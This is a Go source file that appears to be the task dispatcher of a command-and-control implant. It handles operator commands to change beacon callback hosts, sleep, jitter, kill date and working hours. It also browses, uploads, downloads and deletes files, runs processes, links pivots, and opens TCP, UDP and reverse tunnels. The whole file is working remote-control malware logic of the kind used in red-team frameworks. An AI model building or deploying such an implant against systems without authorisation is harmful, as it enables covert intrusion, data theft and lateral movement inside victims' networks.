package main

import "bytes"

type commander struct {
	agent *agent
}

func (c *commander) ProcessCommandTasks(recv []byte, out *wirePacker, conn connector) {
	if len(recv) < 8 {
		return
	}
	in := newLittleReader(recv)
	packerSize := in.Uint32()
	if packerSize > uint32(len(recv)-4) {
		return
	}
	limit := int(packerSize) + 4
	for in.Pos() < limit && in.Remaining() >= 4 {
		commandID := in.Uint32()
		switch commandID {
		case commandHelloWorld:
			c.cmdHelloWorld(commandID, in, out)
		case commandRotateKey:
			c.cmdRotateKey(commandID, in, out)
		case commandBCHosts:
			c.cmdBeaconConfigHosts(commandID, in, out, conn)
		case commandJobList:
			c.cmdJobsList(commandID, in, out)
		case commandJobsKill:
			c.cmdJobsKill(commandID, in, out)
		case commandProfile:
			c.cmdProfile(commandID, in, out, conn)
		case commandTerminate:
			c.cmdTerminate(commandID, in)
		case commandSaveMemory:
			c.cmdSaveMemory(in)
		case commandCat:
			c.cmdCat(commandID, in, out)
		case commandCD:
			c.cmdCD(commandID, in, out)
		case commandCopy:
			c.cmdCopy(commandID, in, out)
		case commandDownload:
			c.cmdDownload(commandID, in, out)
		case commandDownloadState:
			c.cmdDownloadState(commandID, in, out)
		case commandLS:
			c.cmdLS(commandID, in, out)
		case commandMkdir:
			c.cmdMkdir(commandID, in, out)
		case commandMV:
			c.cmdMV(commandID, in, out)
		case commandPWD:
			c.cmdPWD(commandID, in, out)
		case commandRM:
			c.cmdRM(commandID, in, out)
		case commandUpload:
			c.cmdUpload(commandID, in, out)
		case commandLink:
			c.cmdLink(commandID, in, out)
		case commandPivotExec:
			c.cmdPivotExec(in)
		case commandUnlink:
			c.cmdUnlink(commandID, in, out)
		case commandTunnelStartTCP:
			c.cmdTunnelStartTCP(in, out)
		case commandTunnelStartUDP:
			c.cmdTunnelStartUDP(in, out)
		case commandTunnelWriteTCP:
			c.cmdTunnelWriteTCP(in, out)
		case commandTunnelWriteUDP:
			c.cmdTunnelWriteUDP(in)
		case commandTunnelPause:
			c.agent.proxyfire.ConnectPause(in.Uint32())
		case commandTunnelResume:
			c.agent.proxyfire.ConnectResume(in.Uint32())
		case commandTunnelClose:
			c.agent.proxyfire.ConnectClose(in.Uint32())
		case commandTunnelReverse:
			c.cmdTunnelReverse(in, out)
		case commandShellStart:
			c.cmdShellStart(in, out)
		case commandShellWrite:
			c.cmdShellWrite(in)
		case commandPSKill:
			c.cmdPSKill(commandID, in, out)
		case commandPSRun:
			c.cmdPSRun(in, out)
		case commandGetUID, commandPSList:
			c.cmdUnsupportedWithParsedTask(commandID, in, out)
		default:
			continue
		}
	}
}

func (c *commander) cmdHelloWorld(commandID uint32, in *littleReader, out *wirePacker) {
	taskID := in.Uint32()
	out.Pack32(taskID)
	out.Pack32(commandID)
	out.PackString("Hello World!")
}

func (c *commander) cmdRotateKey(commandID uint32, in *littleReader, out *wirePacker) {
	taskID := in.Uint32()
	key, err := randomBytes(16)
	if err != nil {
		packCommandError(out, taskID, 87)
		return
	}
	if len(c.agent.pendingSessionKey) != 16 {
		packCommandError(out, taskID, 87)
		return
	}
	copy(c.agent.pendingSessionKey, key)
	c.agent.hasPendingSessionKey = true
	out.Pack32(taskID)
	out.Pack32(commandID)
	out.PackBytes(key)
}

func (c *commander) cmdBeaconConfigHosts(commandID uint32, in *littleReader, out *wirePacker, conn connector) {
	subcommand := in.Uint32()
	packPrefix := func(taskID uint32) {
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
	}
	connUnavailable := func() bool {
		if conn != nil {
			return false
		}
		packHostMessage(out, false, "Hosts command failed: connector is not available\n")
		return true
	}
	switch subcommand {
	case 1:
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		conn.HostsList(out)
	case 2:
		index := in.Uint32()
		host := in.String()
		port := uint16(in.Uint32())
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		conn.HostAdd(index, host, port, out)
	case 3:
		index := in.Uint32()
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		conn.HostRemove(index, out)
	case 4:
		mode := in.Uint32()
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		conn.HostSetMode(mode, out)
	case 5:
		index := in.Uint32()
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		conn.HostSwitch(index, out)
	default:
		taskID := in.Uint32()
		packPrefix(taskID)
		if connUnavailable() {
			return
		}
		packHostMessage(out, false, "Hosts command failed: unknown subcommand\n")
	}
}

func (c *commander) cmdJobsList(commandID uint32, in *littleReader, out *wirePacker) {
	taskID := in.Uint32()
	out.Pack32(taskID)
	out.Pack32(commandID)
	c.ensureJobController().PackJobsList(out)
}

func (c *commander) cmdJobsKill(commandID uint32, in *littleReader, out *wirePacker) {
	jobID := in.Uint32()
	taskID := in.Uint32()
	out.Pack32(taskID)
	out.Pack32(commandID)
	if c.ensureJobController().Kill(jobID) {
		out.Pack8(1)
	} else {
		out.Pack8(0)
	}
	out.Pack32(jobID)
}

func (c *commander) cmdProfile(commandID uint32, in *littleReader, out *wirePacker, conn connector) {
	subcommand := in.Uint32()
	switch subcommand {
	case 1:
		sleep := in.Uint32()
		jitter := in.Uint32()
		taskID := in.Uint32()
		c.agent.config.SleepDelay = sleep
		c.agent.config.JitterDelay = jitter
		if dns, ok := conn.(*dnsConnector); ok {
			dns.sleepDelaySeconds = sleep
		}
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(c.agent.config.SleepDelay)
		out.Pack32(c.agent.config.JitterDelay)
	case 2:
		size := in.Uint32()
		taskID := in.Uint32()
		c.agent.config.DownloadChunkSize = size
		c.ensureDownloader().chunkSize = size
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(c.agent.config.DownloadChunkSize)
	case 3:
		killDate := in.Uint32()
		taskID := in.Uint32()
		c.agent.config.KillDate = killDate
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(c.agent.config.KillDate)
	case 4:
		workingTime := in.Uint32()
		taskID := in.Uint32()
		c.agent.config.WorkingTime = workingTime
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(c.agent.config.WorkingTime)
	case 5:
		if c.agent.config.Transport != transportDNS {
			return
		}
		enabled := in.Uint32()
		sleep := in.Uint32()
		jitter := in.Uint32()
		taskID := in.Uint32()
		c.agent.config.DNS.BurstEnabled = enabled
		c.agent.config.DNS.BurstSleep = sleep
		c.agent.config.DNS.BurstJitter = jitter
		if dns, ok := conn.(*dnsConnector); ok {
			dns.burstEnabled = enabled
			dns.burstSleep = sleep
			dns.burstJitter = jitter
		}
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(enabled)
		out.Pack32(sleep)
		out.Pack32(jitter)
	case 6:
		if c.agent.config.Transport != transportDNS {
			return
		}
		taskID := in.Uint32()
		out.Pack32(taskID)
		out.Pack32(commandID)
		out.Pack32(subcommand)
		out.Pack32(c.agent.config.DNS.BurstEnabled)
		out.Pack32(c.agent.config.DNS.BurstSleep)
		out.Pack32(c.agent.config.DNS.BurstJitter)
	}
}

func (c *commander) cmdTerminate(commandID uint32, in *littleReader) {
	c.agent.config.ExitMethod = uint32(byte(in.Uint32()))
	c.agent.config.ExitTaskID = in.Uint32()
	c.agent.active = false
}

func (c *commander) cmdSaveMemory(in *littleReader) {
	memoryID := in.Uint32()
	totalSize := in.Uint32()
	data := in.Bytes()
	_ = in.Uint32()
	c.agent.memorySaver.writeMemoryData(memoryID, totalSize, data)
}

func (c *commander) cmdUpload(commandID uint32, in *littleReader, out *wirePacker) {
	memoryID := in.Uint32()
	path := pathString(in.Bytes())
	taskID := in.Uint32()
	out.Pack32(taskID)

	if c.agent.memorySaver == nil {
		return
	}
	chunk, ok := c.agent.memorySaver.chunks[memoryID]
	if !ok {
		return
	}
	defer c.agent.memorySaver.removeMemoryData(memoryID)

	if !chunk.complete {
		out.Pack32(commandError)
		out.Pack32(2)
		return
	}

	if err := c.writeUploadFile(path, chunk.buffer); err != nil {
		out.Pack32(commandError)
		out.Pack32(errnoForError(err))
		return
	}
	out.Pack32(commandID)
}

func (c *commander) cmdLink(commandID uint32, in *littleReader, out *wirePacker) {
	pivotType := in.Uint32()
	if byte(pivotType) != pivotTypeTCP {
		return
	}
	address := in.String()
	port := uint16(in.Uint32())
	taskID := in.Uint32()
	c.agent.pivotter.LinkPivotTCP(taskID, commandID, address, port, out)
}

func (c *commander) cmdPivotExec(in *littleReader) {
	pivotID := in.Uint32()
	data := in.Bytes()
	_ = in.Uint32()
	c.agent.pivotter.WritePivot(pivotID, data)
}

func (c *commander) cmdUnlink(commandID uint32, in *littleReader, out *wirePacker) {
	pivotID := in.Uint32()
	taskID := in.Uint32()
	c.agent.pivotter.UnlinkPivot(taskID, commandID, pivotID, out)
}

func (c *commander) cmdTunnelStartTCP(in *littleReader, out *wirePacker) {
	channelID := in.Uint32()
	tunnelType := in.Uint32()
	address := in.String()
	port := uint16(in.Uint32())
	_ = in.Uint32()
	c.agent.proxyfire.ConnectMessageTCP(channelID, tunnelType, address, port, out)
}

func (c *commander) cmdTunnelStartUDP(in *littleReader, out *wirePacker) {
	channelID := in.Uint32()
	address := in.String()
	port := uint16(in.Uint32())
	_ = in.Uint32()
	c.agent.proxyfire.ConnectMessageUDP(channelID, address, port, out)
}

func (c *commander) cmdTunnelWriteTCP(in *littleReader, out *wirePacker) {
	channelID := in.Uint32()
	data := in.Bytes()
	_ = in.Uint32()
	c.agent.proxyfire.ConnectWriteTCP(channelID, data, out)
}

func (c *commander) cmdTunnelWriteUDP(in *littleReader) {
	channelID := in.Uint32()
	data := in.Bytes()
	_ = in.Uint32()
	c.agent.proxyfire.ConnectWriteUDP(channelID, data)
}

func (c *commander) cmdTunnelReverse(in *littleReader, out *wirePacker) {
	tunnelID := in.Uint32()
	port := uint16(in.Uint32())
	_ = in.Uint32()
	c.agent.proxyfire.ConnectMessageReverse(tunnelID, port, out)
}

func (c *commander) cmdShellStart(in *littleReader, out *wirePacker) {
	shellID := in.Uint32()
	_ = in.Bytes()
	_ = in.Uint32()
	out.Pack32(shellID)
	out.Pack32(commandJob)
	out.Pack8(jobTypeShell)
	out.Pack8(jobStateFinished)
	out.Pack32(errnoNotSupported)
}

func (c *commander) cmdShellWrite(in *littleReader) {
	_ = in.Uint32()
	_ = in.Bytes()
	_ = in.Uint32()
}

func (c *commander) cmdPSRun(in *littleReader, out *wirePacker) {
	progOutput := in.Uint8()
	_ = in.Uint8()
	_ = in.Uint32()
	args := in.Bytes()
	taskID := in.Uint32()
	argv := spaceDelimitedArgs(args)
	if len(argv) == 0 {
		packCommandError(out, taskID, errnoInvalidArg)
		return
	}

	pid, err := c.ensureJobController().StartProcess(taskID, progOutput != 0, argv)
	if err != nil {
		packCommandError(out, taskID, errnoGeneric)
		return
	}

	out.Pack32(taskID)
	out.Pack32(commandPSRun)
	out.Pack32(pid)
	out.Pack8(progOutput)
	out.PackBytes(args)
}

func spaceDelimitedArgs(args []byte) []string {
	if nul := bytes.IndexByte(args, 0); nul >= 0 {
		args = args[:nul]
	}
	fields := bytes.FieldsFunc(args, func(r rune) bool {
		return r == ' '
	})
	argv := make([]string, 0, len(fields))
	for _, field := range fields {
		argv = append(argv, string(field))
	}
	return argv
}

func (c *commander) ensureJobController() *jobController {
	if c.agent.jober == nil {
		c.agent.jober = newJobController()
	}
	return c.agent.jober
}

func (c *commander) cmdUnsupportedWithParsedTask(commandID uint32, in *littleReader, out *wirePacker) {
	taskID := in.Uint32()
	out.Pack32(taskID)
	out.Pack32(commandError)
	out.Pack32(errnoNotSupported)
}

func packCommandError(out *wirePacker, taskID uint32, errno uint32) {
	out.Pack32(taskID)
	out.Pack32(commandError)
	out.Pack32(errno)
}

func (c *commander) Exit(out *wirePacker) {
	out.Pack32(c.agent.config.ExitTaskID)
	out.Pack32(commandTerminate)
	out.Pack32(c.agent.config.ExitMethod)
}
